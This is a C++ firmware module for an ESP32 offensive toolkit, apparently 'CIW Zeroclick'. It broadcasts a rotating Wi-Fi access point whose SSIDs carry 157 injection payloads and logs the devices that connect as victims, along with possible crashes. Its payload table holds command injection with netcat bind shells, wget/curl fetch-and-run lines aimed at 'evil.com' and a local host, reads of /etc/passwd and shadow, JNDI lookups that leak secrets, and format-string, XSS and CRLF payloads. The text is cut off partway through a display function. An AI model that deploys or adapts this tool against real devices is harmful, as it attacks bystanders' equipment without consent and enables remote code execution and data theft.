#pragma once
// CIW Zeroclick - faithful port of V1 ciwZeroclickMenu() + helpers.
// A rotating-SSID softAP "zero-click" fuzz framework: it cycles a softAP through
// a table of injection-payload SSIDs (command/overflow/format/xss/jndi/... 157
// in 14 categories), and an AP event handler logs every station that connects
// (zero-click victims) plus "crash" alerts for stations that reconnect-drop in
// under 10s. Pixel-exact to V1: main menu, category multi-select, broadcast
// status, device list, alert list, rotation-interval entry.
//
// Deviation from V1 (noted): V1 wrote the 157 payloads to /evil/ciw/payloads.json
// and stream-parsed them back with ArduinoJson. The V2 build has no ArduinoJson,
// so the same 157 payloads are embedded here as a static table and filtered by
// the category bitmask in RAM - identical payloads, no SD/JSON dependency. The
// NeoPixel alert blink is dropped (device-specific, no facade hook).
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/theme.h"
#include "../../core/layout.h"   // responsive layout helpers (lay::)

namespace evil {
namespace ciw {

enum Cat : uint8_t {
  C_CMD = 0, C_OVERFLOW, C_FMT, C_PROBE, C_ESC, C_SERIAL,
  C_ENC, C_CHAIN, C_HEAP, C_XSS, C_PATH, C_CRLF, C_JNDI, C_NOSQL, CAT_COUNT
};

static const char* const kCatNames[] = {
  "wifi_cmd", "wifi_overflow", "wifi_fmt", "wifi_probe", "wifi_esc", "wifi_serial",
  "wifi_enc", "wifi_chain", "wifi_heap", "wifi_xss", "wifi_path", "wifi_crlf",
  "wifi_jndi", "wifi_nosql"
};

struct PayloadDef { const char* t; uint8_t cat; };

// The 157 default payloads, verbatim from V1 ciwEnsurePayloadsFile() (the stored
// strings keep their literal backslash-escapes, exactly as V1 wrote them to SD).
static const PayloadDef kPayloads[] = {
  // wifi_cmd (25)
  {"|reboot|", C_CMD}, {"&reboot&", C_CMD}, {"`reboot`", C_CMD}, {"$reboot$", C_CMD},
  {";reboot;", C_CMD}, {"$(reboot)", C_CMD}, {"|shutdown -r|", C_CMD}, {"&cat /etc/passwd", C_CMD},
  {"reboot\\nreboot", C_CMD}, {"reboot\\r\\nreboot", C_CMD}, {"|../../bin/sh|", C_CMD},
  {"${IFS}reboot", C_CMD}, {"*;reboot", C_CMD}, {"$(echo reboot|sh)", C_CMD},
  {"reboot\\x00ignored", C_CMD}, {"|nc -lp 4444 -e sh|", C_CMD}, {"&wget evil.com/x&", C_CMD},
  {"$(curl evil.com)", C_CMD}, {"|id>/tmp/pwn|", C_CMD}, {"\\x00|reboot|", C_CMD},
  {"& ping -n 3 127.0.0.1 &", C_CMD}, {"|powershell -c reboot|", C_CMD}, {"`busybox reboot`", C_CMD},
  {"$(kill -9 1)", C_CMD}, {"|/bin/busybox telnetd|", C_CMD},
  // wifi_overflow (26)
  {"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", C_OVERFLOW},
  {"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", C_OVERFLOW},
  {"\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41", C_OVERFLOW},
  {"\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00", C_OVERFLOW},
  {"\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f\\x7f", C_OVERFLOW},
  {"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", C_OVERFLOW},
  {"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", C_OVERFLOW},
  {"AAAAAAAAAAAAAAAA\\x00AAAAAAAAAAAAAAAA", C_OVERFLOW},
  {"AAAAAAAAAAAAAAAAAAAAAAAAAAAA\\r\\nAA", C_OVERFLOW},
  {"\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff", C_OVERFLOW},
  {"AAAAAAAA\\x00\\x00\\x00\\x00AAAAAAAA", C_OVERFLOW},
  {"%s%s%s%sAAAAAAAAAAAAAAAAAAAAAAAAAAAA", C_OVERFLOW},
  {"DEAD\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41DEAD", C_OVERFLOW},
  {"\\x41\\x41\\x41\\x41\\x42\\x42\\x42\\x42\\x43\\x43\\x43\\x43\\x44\\x44\\x44\\x44", C_OVERFLOW},
  {"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\\x00", C_OVERFLOW},
  {"A", C_OVERFLOW}, {"", C_OVERFLOW}, {" ", C_OVERFLOW},
  {"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAA%n", C_OVERFLOW},
  {"\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80\\x80", C_OVERFLOW},
  {"\\x01\\x02\\x03\\x04\\x05\\x06\\x07\\x08\\x09\\x0a\\x0b\\x0c\\x0d\\x0e\\x0f\\x10", C_OVERFLOW},
  {"ABCDEFGHIJKLMNOPQRSTUVWXYZ123456", C_OVERFLOW},
  {"\\xfe\\xff\\xfe\\xff\\xfe\\xff\\xfe\\xff\\xfe\\xff\\xfe\\xff\\xfe\\xff\\xfe\\xff", C_OVERFLOW},
  {"\\x00AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", C_OVERFLOW},
  {"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\\x00", C_OVERFLOW},
  {"\\xde\\xad\\xbe\\xef\\xde\\xad\\xbe\\xef\\xde\\xad\\xbe\\xef\\xde\\xad\\xbe\\xef", C_OVERFLOW},
  // wifi_fmt (15)
  {"%s%s%s%s%s", C_FMT}, {"%n%n%n%n", C_FMT}, {"%x%x%x%x", C_FMT}, {"%p%p%p%p", C_FMT},
  {"%d%d%d%d%d%d", C_FMT}, {"AAAA%08x%08x%08x", C_FMT}, {"%s%s%s%s%s%s%s%s%s%s", C_FMT},
  {"%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x", C_FMT}, {"%08x.%08x.%08x.%08x", C_FMT},
  {"%n%n%n%n%n%n%n%n", C_FMT}, {"%hn%hn%hn%hn", C_FMT}, {"%1$s%2$s%3$s", C_FMT},
  {"%1$n%2$n", C_FMT}, {"%.9999d", C_FMT},
  {"%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c%c", C_FMT},
  // wifi_probe (14)
  {"", C_PROBE}, {" ", C_PROBE}, {"\\x00", C_PROBE},
  {"\\x01\\x02\\x03\\x04\\x05\\x06\\x07\\x08", C_PROBE}, {"\\t\\n\\r\\t\\n\\r\\t\\n", C_PROBE},
  {"\\xe2\\x80\\x8b\\xe2\\x80\\x8b\\xe2\\x80\\x8b", C_PROBE}, {"ValidSSID\\xff", C_PROBE},
  {"Test\\x00Hidden", C_PROBE}, {"\\xef\\xbb\\xbfBOM_SSID", C_PROBE},
  {"\\x1b[0m\\x1b[0m\\x1b[0m\\x1b[0m", C_PROBE}, {"\\xe2\\x80\\xaeSSID_SPOOF", C_PROBE},
  {"DIRECT-xx-SPOOF", C_PROBE}, {"\\xc0\\x80\\xc0\\x80\\xc0\\x80\\xc0\\x80", C_PROBE},
  {"\\xed\\xa0\\x80\\xed\\xa0\\x80", C_PROBE},
  // wifi_esc (8)
  {"\\x1b[2J\\x1b[H", C_ESC}, {"\\x1b]0;HACKED\\x07", C_ESC}, {"\\x1b[6n", C_ESC},
  {"\\x1b[?47h", C_ESC}, {"\\x1b[31mERROR\\x1b[0m", C_ESC}, {"\\x1b[1A\\x1b[2K", C_ESC},
  {"\\x1b[32mroot@srv\\x1b[0m", C_ESC}, {"\\x1b[8m", C_ESC},
  // wifi_serial (13)
  {"\",\"admin\":true,\"x\":\"", C_SERIAL}, {"</name><admin>1</admin>", C_SERIAL},
  {"'; DROP TABLE wifi;--", C_SERIAL}, {"{\"role\":\"admin\"}", C_SERIAL},
  {"key=val\\nnewsection", C_SERIAL}, {"{{7*7}}", C_SERIAL}, {"<%= system('id') %>", C_SERIAL},
  {"${7*7}", C_SERIAL}, {"=CMD(\\\"calc\\\")", C_SERIAL}, {"-1+1+cmd|'/C calc'!A0", C_SERIAL},
  {"+1+cmd|'/C calc'!A0", C_SERIAL}, {"!!python/object/apply:os.system ['reboot']", C_SERIAL},
  {"O:8:\\\"stdClass\\\":0:{}", C_SERIAL},
  // wifi_enc (8)
  {"\\uff04(reboot)", C_ENC}, {"\\uff5creboot\\uff5c", C_ENC}, {"\\uff1breboot\\uff1b", C_ENC},
  {"%7Creboot%7C", C_ENC}, {"%24(reboot)", C_ENC}, {"\\u0060reboot\\u0060", C_ENC},
  {"&vert;reboot&vert;", C_ENC}, {"\\xc0\\xafetc\\xc0\\xafpasswd", C_ENC},
  // wifi_chain (8)
  {"$(", C_CHAIN}, {"reboot)", C_CHAIN}, {"|nc 192.168.4.1", C_CHAIN}, {"4444 -e /bin/sh|", C_CHAIN},
  {"%x%x%x%x_LEAK", C_CHAIN}, {"%n%n_WRITE", C_CHAIN}, {"wget http://192.168", C_CHAIN},
  {".4.1/x -O-|sh", C_CHAIN},
  // wifi_heap (8)
  {"\\x00\\x00\\x00\\x00\\x11\\x00\\x00\\x00", C_HEAP}, {"\\x41\\x00\\x00\\x00\\x41\\x00\\x00\\x00", C_HEAP},
  {"\\xde\\xad\\xbe\\xef", C_HEAP}, {"\\x01\\x01\\x01\\x01\\x01\\x01\\x01\\x01", C_HEAP},
  {"\\xfe\\xfe\\xfe\\xfe\\xfe\\xfe\\xfe\\xfe", C_HEAP},
  {"\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x08\\x04\\x00\\x40", C_HEAP}, {"\\xba\\xad\\xf0\\x0d", C_HEAP},
  {"\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x00\\x00\\x00\\x41", C_HEAP},
  // wifi_xss (8)
  {"<script>alert(1)</script>", C_XSS}, {"<img src=x onerror=alert(1)>", C_XSS},
  {"<svg onload=alert(1)>", C_XSS}, {"<body onload=alert(1)>", C_XSS},
  {"<details open ontoggle=alert(1)>", C_XSS}, {"<iframe src=javascript:alert(1)>", C_XSS},
  {"';alert(1)//", C_XSS}, {"<marquee onstart=alert(1)>", C_XSS},
  // wifi_path (6)
  {"../../../etc/shadow", C_PATH}, {"..\\\\..\\\\..\\\\etc\\\\shadow", C_PATH},
  {"%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", C_PATH}, {"/proc/self/environ", C_PATH},
  {"..\\\\..\\\\..\\\\windows\\\\system32", C_PATH}, {"/dev/urandom", C_PATH},
  // wifi_crlf (6)
  {"\\r\\nX-Injected: true", C_CRLF}, {"%0d%0aSet-Cookie:pwned=1", C_CRLF},
  {"\\r\\nLocation: http://evil", C_CRLF}, {"\\r\\n\\r\\n<html>injected", C_CRLF},
  {"\\r\\nTransfer-Encoding:chunked", C_CRLF}, {"\\r\\nContent-Length:0\\r\\n\\r\\n", C_CRLF},
  // wifi_jndi (6)
  {"${jndi:ldap://evil/x}", C_JNDI}, {"${jndi:dns://evil/x}", C_JNDI}, {"${env:AWS_SECRET}", C_JNDI},
  {"${sys:java.version}", C_JNDI}, {"${jndi:rmi://evil/x}", C_JNDI}, {"${${lower:j}ndi:ldap://x}", C_JNDI},
  // wifi_nosql (6)
  {"admin' || '1'=='1", C_NOSQL}, {"{\"$ne\":1}", C_NOSQL}, {"{\"$regex\":\".*\"}", C_NOSQL},
  {"{\"$where\":\"sleep(5000)\"}", C_NOSQL}, {"*)(objectClass=*)", C_NOSQL}, {"admin)(!(&(1=0", C_NOSQL},
};
static const int kPayloadCount = sizeof(kPayloads) / sizeof(kPayloads[0]);

// Device / alert tracking, updated from the AP event handler (async).
struct Dev   { uint8_t mac[6]; unsigned long connectTime; int payloadIdx; const char* ssid; };
struct Alert { uint8_t mac[6]; char ssid[33]; unsigned long durationMs; };

static Dev*   s_devs   = nullptr;
static int    s_devCount = 0;
static Alert* s_alerts = nullptr;
static int    s_alertCount = 0;
static int    s_alertHead = 0;
static int    s_curIdx = 0;
static int    s_activeCount = 0;          // payloads in the current filter
static const char* s_curSsid = "";        // SSID of the current payload (for alerts)
static wifi_event_id_t s_evtId = 0;

// ---- Web-launch hooks (used only by the captive-portal CIW dashboard) --------
// The V1 CIW was a global background broadcaster driven straight from the web
// handlers. V2 drives the broadcast from CiwZeroclickModule, so the web deploy
// handler stages its chosen filter/rotation here and asks the Kernel to run the
// module (kernelRequestModule). enter() honors s_webLaunch to start broadcasting
// immediately, skipping the on-device menu; loop() honors s_webStop to end it.
// s_broadcasting mirrors the module's broadcasting_ so web /api/ciw/status can
// read it without touching the module instance. When s_webLaunch is false every
// field here is inert and the module behaves exactly as a normal menu launch.
static volatile bool  s_broadcasting  = false;   // readable by the web status route
static uint16_t       s_webCats       = 0x3FFF;  // category bitmask staged by /deploy
static unsigned long  s_webRotationMs = 5000;    // rotation staged by /deploy (optional)
static volatile bool  s_webLaunch     = false;   // set by /deploy, consumed by enter()
static volatile bool  s_webStop       = false;   // set by /stop, consumed by loop()

}  // namespace ciw

class CiwZeroclickModule : public Module {
 public:
  const char* name() const override { return "CIW Zeroclick"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 12; }

  bool enter(Context& ctx) override {
    (void)ctx;
    radio().acquire(Radio::WIFI);
    webMode_ = false;
    // Web-launch path (captive-portal CIW dashboard "Start Broadcast"): the deploy
    // handler staged a filter/rotation and requested this module. Honor it here by
    // starting the broadcast straight away and skipping the on-device menu. Any
    // normal menu launch has s_webLaunch == false and reaches runMenu() untouched.
    if (ciw::s_webLaunch) {
      ciw::s_webLaunch = false;
      ciw::s_webStop   = false;
      selectedCats_    = ciw::s_webCats;
      rotationMs_      = ciw::s_webRotationMs;
      if (startBroadcast()) { webMode_ = true; lastDraw_ = 0; }
      // startBroadcast() can only fail with an empty filter, which the deploy
      // handler already rejects (HTTP 400); if it somehow does, fall through to
      // the normal menu rather than spin on a dead broadcast.
    }
    return true;
  }

  Tick loop(Context& ctx) override {
    if (webMode_) {
      // Non-blocking broadcast loop for the web-launched case: keep the SSID
      // rotation ticking each frame (the Kernel pumps the captive portal in
      // parallel so the dashboard stays live), and end on web Stop or device Back.
      if (ciw::s_webStop) { ciw::s_webStop = false; return Tick::DONE; }
      tickBroadcast();
      if (millis() - lastDraw_ > 500) { lastDraw_ = millis(); drawWebStatus(ctx); }
      if (ctx.nav == Nav::BACK) return Tick::DONE;
      return Tick::CONTINUE;
    }
    runMenu(ctx);       // the whole CIW UI, blocking (same pattern as IR/Chameleon)
    return Tick::DONE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    stopBroadcast();
    radio().release();
  }

  // V1 serial verbs ciw_stop / ciw_status (ino ~4292). Reachable only while this
  // module is the active one (V2 one-module model: the kernel routes unrecognised
  // serial lines to the running module's onSerial). Drives the broadcaster flag
  // (broadcasting_) and the shared rotation/device/alert counters; no logic is
  // duplicated. NOTE: a normal menu launch stays inside the blocking runMenu()
  // loop, so these are only actually pumped in the web-launched (non-blocking)
  // broadcast; the hook itself is byte-faithful either way.
  bool onSerial(const char* line) override {
    String a(line); a.trim();
    if (a == "ciw_stop") {
      stopBroadcast();
      Serial.println(F("CIW: Broadcast stopped"));
      return true;
    }
    if (a == "ciw_status") {
      Serial.println(F("---CIW Status---"));
      Serial.println("Broadcasting: " + String(broadcasting_ ? "yes" : "no"));
      if (broadcasting_) {
        Serial.println("Payload: " + String(ciw::s_curIdx + 1) + "/" + String((int)ciw::s_activeCount));
        Serial.println("SSID: " + String(ciw::kPayloads[active_[ciw::s_curIdx]].t));
      }
      Serial.println("Devices: " + String(ciw::s_devCount));
      Serial.println("Alerts: " + String(ciw::s_alertCount));
      Serial.println(F("----------------"));
      return true;
    }
    return false;
  }

 private:
  uint16_t selectedCats_ = 0x3FFF;          // 14 categories, all on (bits 0..13)
  unsigned long rotationMs_ = 5000;
  bool broadcasting_ = false;
  bool webMode_ = false;                    // true when launched from the web dashboard
  unsigned long lastDraw_ = 0;              // throttles the web-mode status redraw
  int  active_[ciw::kPayloadCount];         // indices passing the category filter
  unsigned long lastRotation_ = 0;

  // ---- polling helper: one Nav + one char per call ----
  void poll(Nav& n, char& c) {
    Input* in = board().input;
    in->update();
    n = in->next();
    c = in->nextChar();
  }

  // ---- AP event handler (static) ----
  static void onWifiEvent(WiFiEvent_t event, WiFiEventInfo_t info) {
    using namespace ciw;
    if (event == ARDUINO_EVENT_WIFI_AP_STACONNECTED) {
      if (s_devs && s_devCount < 10) {
        memcpy(s_devs[s_devCount].mac, info.wifi_ap_staconnected.mac, 6);
        s_devs[s_devCount].connectTime = millis();
        s_devs[s_devCount].payloadIdx = s_curIdx;
        s_devs[s_devCount].ssid = s_curSsid;   // SSID the station connected under (V1: ciwDevices[].payloadIdx)
        s_devCount++;
      }
    } else if (event == ARDUINO_EVENT_WIFI_AP_STADISCONNECTED) {
      uint8_t* m = info.wifi_ap_stadisconnected.mac;
      for (int i = 0; i < s_devCount; i++) {
        if (memcmp(s_devs[i].mac, m, 6) == 0) {
          unsigned long dur = millis() - s_devs[i].connectTime;
          if (dur < 10000 && s_alerts) {       // quick disconnect = potential crash
            int idx = s_alertHead;
            memcpy(s_alerts[idx].mac, m, 6);
            // V1 logs the SSID the station CONNECTED under, not the currently
            // broadcasting one (the softAP may have rotated meanwhile).
            strncpy(s_alerts[idx].ssid, s_devs[i].ssid ? s_devs[i].ssid : "", 32);
            s_alerts[idx].ssid[32] = '\0';
            s_alerts[idx].durationMs = dur;
            s_alertHead = (s_alertHead + 1) % 10;
            if (s_alertCount < 10) s_alertCount++;
          }
          s_devs[i] = s_devs[s_devCount - 1];
          s_devCount--;
          break;
        }
      }
    }
  }

  // ---- broadcast engine (V1 ciwStartBroadcast/Tick/Stop) ----
  void applySsid() {
    char ssid[33];
    strncpy(ssid, ciw::kPayloads[active_[ciw::s_curIdx]].t, 32);
    ssid[32] = '\0';
    ciw::s_curSsid = ciw::kPayloads[active_[ciw::s_curIdx]].t;
    WiFi.softAP(ssid, nullptr, 1, false, 10);
  }

  bool startBroadcast() {
    using namespace ciw;
    s_activeCount = 0;
    for (int i = 0; i < kPayloadCount; i++)
      if (selectedCats_ & (1 << kPayloads[i].cat)) active_[s_activeCount++] = i;
    if (s_activeCount == 0) return false;

    s_evtId = WiFi.onEvent(onWifiEvent);
    WiFi.mode(WIFI_MODE_AP);
    s_curIdx = 0;
    if (!s_devs)   s_devs   = (Dev*)malloc(10 * sizeof(Dev));
    if (!s_alerts) s_alerts = (Alert*)malloc(10 * sizeof(Alert));
    s_devCount = 0; s_alertCount = 0; s_alertHead = 0;
    applySsid();
    lastRotation_ = millis();
    broadcasting_ = true;
    ciw::s_broadcasting = true;   // expose to the web /api/ciw/status route
    return true;
  }

  void tickBroadcast() {
    if (!broadcasting_ || ciw::s_activeCount == 0) return;
    if (millis() - lastRotation_ >= rotationMs_) {
      ciw::s_curIdx = (ciw::s_curIdx + 1) % ciw::s_activeCount;
      applySsid();
      lastRotation_ = millis();
    }
  }

  void stopBroadcast() {
    using namespace ciw;
    if (!broadcasting_) return;
    WiFi.softAPdisconnect(true);
    WiFi.removeEvent(s_evtId);
    broadcasting_ = false;
    ciw::s_broadcasting = false;  // expose to the web /api/ciw/status route
    WiFi.mode(WIFI_MODE_APSTA);   // V1 restores the radio to APSTA after stopping
    delay(10);   // let an in-flight AP event callback finish before freeing
    free(s_devs);   s_devs = nullptr;
    free(s_alerts); s_alerts = nullptr;
    s_devCount = 0; s_alertCount = 0;
  }

  // ---- UI (pixel-exact to V1) ----
  // Menu role colors now come from theme() (menuSelBg / menuTextFocus /
  // menuTextUnfoc) instead of hard-coded Navy/Green/White, so the runtime
  // theme recolors these screens.

  void runMenu(Context& ctx) {
    Display& d = ctx.display;
    int cur = 0;
    const int lineHeight = lay::px(d, 12), optCount = 5;
    for (;;) {
      char l1[32]; snprintf(l1, sizeof l1, "View Devices (%d)", ciw::s_devCount);
      char l2[32]; snprintf(l2, sizeof l2, "View Alerts (%d)", ciw::s_alertCount);
      char l3[32]; snprintf(l3, sizeof l3, "Set Rotation (%lus)", rotationMs_ / 1000);
      const char* labels[5] = {
        "Select Categories",
        broadcasting_ ? "[STOP] Attack" : "[START] Attack",
        l1, l2, l3
      };
      d.clear(theme().menuBg);
      d.setText(color::Cyan, theme().menuBg, lay::title(d));
      d.text(lay::px(d, 5), 0, "CIW Zeroclick");
      for (int i = 0; i < optCount; i++) {
        int y = (i + 1) * lineHeight;
        if (i == cur) { d.fillRect(0, y, d.width(), lineHeight, theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d)); }
        else          { d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d)); }
        d.text(lay::px(d, 5), y, labels[i]);
      }
      d.flush();

      Nav n; char c;
      for (;;) {
        poll(n, c);
        if (n == Nav::UP)   { cur = (cur - 1 + optCount) % optCount; break; }
        if (n == Nav::DOWN) { cur = (cur + 1) % optCount; break; }
        if (n == Nav::SELECT) {
          switch (cur) {
            case 0: selectCategories(ctx); break;
            case 1: if (broadcasting_) stopBroadcast(); else broadcastScreen(ctx); break;
            case 2: viewDevices(ctx); break;
            case 3: viewAlerts(ctx); break;
            case 4: setRotation(ctx); break;
          }
          break;
        }
        if (n == Nav::BACK) { if (broadcasting_) stopBroadcast(); return; }
        delay(10);
      }
    }
  }

  void selectCategories(Context& ctx) {
    Display& d = ctx.display;
    const int total = ciw::CAT_COUNT + 2, lineHeight = lay::px(d, 12), maxVis = 11;
    int cur = 0, top = 0;
    for (;;) {
      d.clear(theme().menuBg);
      for (int i = 0; i < maxVis; i++) {
        int idx = top + i; if (idx >= total) break;
        char lab[32];
        if (idx < ciw::CAT_COUNT) {
          bool sel = (selectedCats_ & (1 << idx)) != 0;
          snprintf(lab, sizeof lab, "%s %s", sel ? "[x]" : "[ ]", ciw::kCatNames[idx]);
        } else if (idx == ciw::CAT_COUNT) snprintf(lab, sizeof lab, ">>> Select All");
        else snprintf(lab, sizeof lab, ">>> Deselect All");
        int y = i * lineHeight;
        if (idx == cur) { d.fillRect(0, y, d.width(), lineHeight, theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d)); }
        else            { d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d)); }
        d.text(lay::px(d, 5), y, lab);
      }
      d.flush();
      Nav n; char c;
      for (;;) {
        poll(n, c);
        if (n == Nav::UP)   { cur = (cur - 1 + total) % total; break; }
        if (n == Nav::DOWN) { cur = (cur + 1) % total; break; }
        if (n == Nav::SELECT) {
          if (cur < ciw::CAT_COUNT) selectedCats_ ^= (1 << cur);
          else if (cur == ciw::CAT_COUNT) selectedCats_ = (1 << ciw::CAT_COUNT) - 1;
          else selectedCats_ = 0;
          break;
        }
        if (n == Nav::BACK) return;
        delay(10);
      }
      if (cur < top) top = cur;
      if (cur >= top + maxVis) top = cur - maxVis + 1;
    }
  }

  void broadcastScreen(Context& ctx) {
    Display& d = ctx.display;
    if (!startBroadcast()) { msg(ctx, "No payloads to broadcast"); return; }
    unsigned long lastDraw = 0;
    for (;;) {
      Nav n; char c; poll(n, c);
      tickBroadcast();
      if (n == Nav::BACK) break;
      if (n == Nav::DOWN) { ciw::s_curIdx = (ciw::s_curIdx + 1) % ciw::s_activeCount; applySsid(); lastRotation_ = millis(); lastDraw = 0; }
      else if (n == Nav::UP) { ciw::s_curIdx = (ciw::s_curIdx - 1 + ciw::s_activeCount) % ciw::s_activeCount; applySsid(); lastRotation_ = millis(); lastDraw = 0; }

      if (millis() - lastDraw > 500) {
        lastDraw = millis();
        int lh = d.fontHeight() + lay::px(d, 2), y = lay::px(d, 2);
        d.clear(theme().menuBg);
        d.setText(color::Green, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), y, "CIW Broadcasting"); y += lh * 2;
        d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
        String ssid = String(ciw::kPayloads[active_[ciw::s_curIdx]].t);
        { int cap = lay::fit(26, d.width() / 6); if ((int)ssid.length() > cap) ssid = ssid.substring(0, cap - 2) + ".."; }
        char b[64];
        snprintf(b, sizeof b, "SSID: %s", ssid.c_str()); d.text(lay::px(d, 5), y, b); y += lh;
        snprintf(b, sizeof b, "Payload: %d/%d", ciw::s_curIdx + 1, ciw::s_activeCount); d.text(lay::px(d, 5), y, b); y += lh;
        snprintf(b, sizeof b, "Cat: %s", ciw::kCatNames[ciw::kPayloads[active_[ciw::s_curIdx]].cat]); d.text(lay::px(d, 5), y, b); y += lh;
        snprintf(b, sizeof b, "Devices: %d", ciw::s_devCount); d.text(lay::px(d, 5), y, b); y += lh;
        if (ciw::s_alertCount > 0) d.setText(color::Red, theme().menuBg, lay::title(d));
        snprintf(b, sizeof b, "Alerts: %d", ciw::s_alertCount); d.text(lay::px(d, 5), y, b); y += lh;
        d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
        unsigned long el = millis() - lastRotation_, rem = (el < rotationMs_) ? (rotationMs_ - el) / 1000 : 0;
        snprintf(b, sizeof b, "Next: %lus", rem); d.text(lay::px(d, 5), y, b); y += lh * 2;
        d.setText(color::DarkGray, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), y, ";/. prev/next  BS stop");
        d.flush();
      }
      delay(10);
    }
    stopBroadcast();
  }

  // Non-blocking status redraw for the web-launched broadcast (mirrors the
  // broadcastScreen layout; the foreground is owned by the module, the web
  // dashboard shows the same figures via /api/ciw/status).
  void drawWebStatus(Context& ctx) {
    Display& d = ctx.display;
    int lh = d.fontHeight() + lay::px(d, 2), y = lay::px(d, 2);
    d.clear(theme().menuBg);
    d.setText(color::Green, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), y, "CIW Broadcasting"); y += lh * 2;
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    String ssid = String(ciw::kPayloads[active_[ciw::s_curIdx]].t);
    { int cap = lay::fit(26, d.width() / 6); if ((int)ssid.length() > cap) ssid = ssid.substring(0, cap - 2) + ".."; }
    char b[64];
    snprintf(b, sizeof b, "SSID: %s", ssid.c_str()); d.text(lay::px(d, 5), y, b); y += lh;
    snprintf(b, sizeof b, "Payload: %d/%d", ciw::s_curIdx + 1, ciw::s_activeCount); d.text(lay::px(d, 5), y, b); y += lh;
    snprintf(b, sizeof b, "Cat: %s", ciw::kCatNames[ciw::kPayloads[active_[ciw::s_curIdx]].cat]); d.text(lay::px(d, 5), y, b); y += lh;
    snprintf(b, sizeof b, "Devices: %d", ciw::s_devCount); d.text(lay::px(d, 5), y, b); y += lh;
    if (ciw::s_alertCount > 0) d.setText(color::Red, theme().menuBg, lay::title(d));
    snprintf(b, sizeof b, "Alerts: %d", ciw::s_alertCount); d.text(lay::px(d, 5), y, b); y += lh * 2;
    d.setText(color::DarkGray, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), y, "Web launch  BS stop");
    d.flush();
  }

  void viewDevices(Context& ctx) {
    Display& d = ctx.display;
    int lh = d.fontHeight() + lay::px(d, 2), y = lay::px(d, 2);
    d.clear(theme().menuBg);
    d.setText(color::Cyan, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), y, "Connected Devices"); y += lh * 2;
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    if (ciw::s_devCount == 0) { d.text(lay::px(d, 5), y, "No devices recorded."); }
    else {
      int shown = ciw::s_devCount < 6 ? ciw::s_devCount : 6;
      for (int i = 0; i < shown; i++) {
        char mac[18]; const uint8_t* m = ciw::s_devs[i].mac;
        snprintf(mac, sizeof mac, "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
        d.text(lay::px(d, 5), y, mac); y += lh;
        int pi = ciw::s_devs[i].payloadIdx;
        if (pi < ciw::s_activeCount) {
          String s = String(ciw::kPayloads[active_[pi]].t);
          { int cap = lay::fit(20, d.width() / 6); if ((int)s.length() > cap) s = s.substring(0, cap - 2) + ".."; }
          d.text(lay::px(d, 5), y, ("  " + s).c_str()); y += lh;
        }
      }
      if (ciw::s_devCount > shown) { char b[16]; snprintf(b, sizeof b, "...%d more", ciw::s_devCount - shown); d.text(lay::px(d, 5), y, b); }
    }
    d.flush();
    waitBack(ctx);
  }

  void viewAlerts(Context& ctx) {
    Display& d = ctx.display;
    int lh = d.fontHeight() + lay::px(d, 2), y = lay::px(d, 2);
    d.clear(theme().menuBg);
    d.setText(color::Red, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), y, "Crash Alerts"); y += lh * 2;
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    if (ciw::s_alertCount == 0) { d.text(lay::px(d, 5), y, "No alerts recorded."); }
    else {
      int shown = ciw::s_alertCount < 4 ? ciw::s_alertCount : 4;
      for (int i = 0; i < shown; i++) {
        int idx = (ciw::s_alertHead - ciw::s_alertCount + i + 10) % 10;
        char mac[18]; const uint8_t* m = ciw::s_alerts[idx].mac;
        snprintf(mac, sizeof mac, "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
        d.text(lay::px(d, 5), y, mac); y += lh;
        String s = String(ciw::s_alerts[idx].ssid);
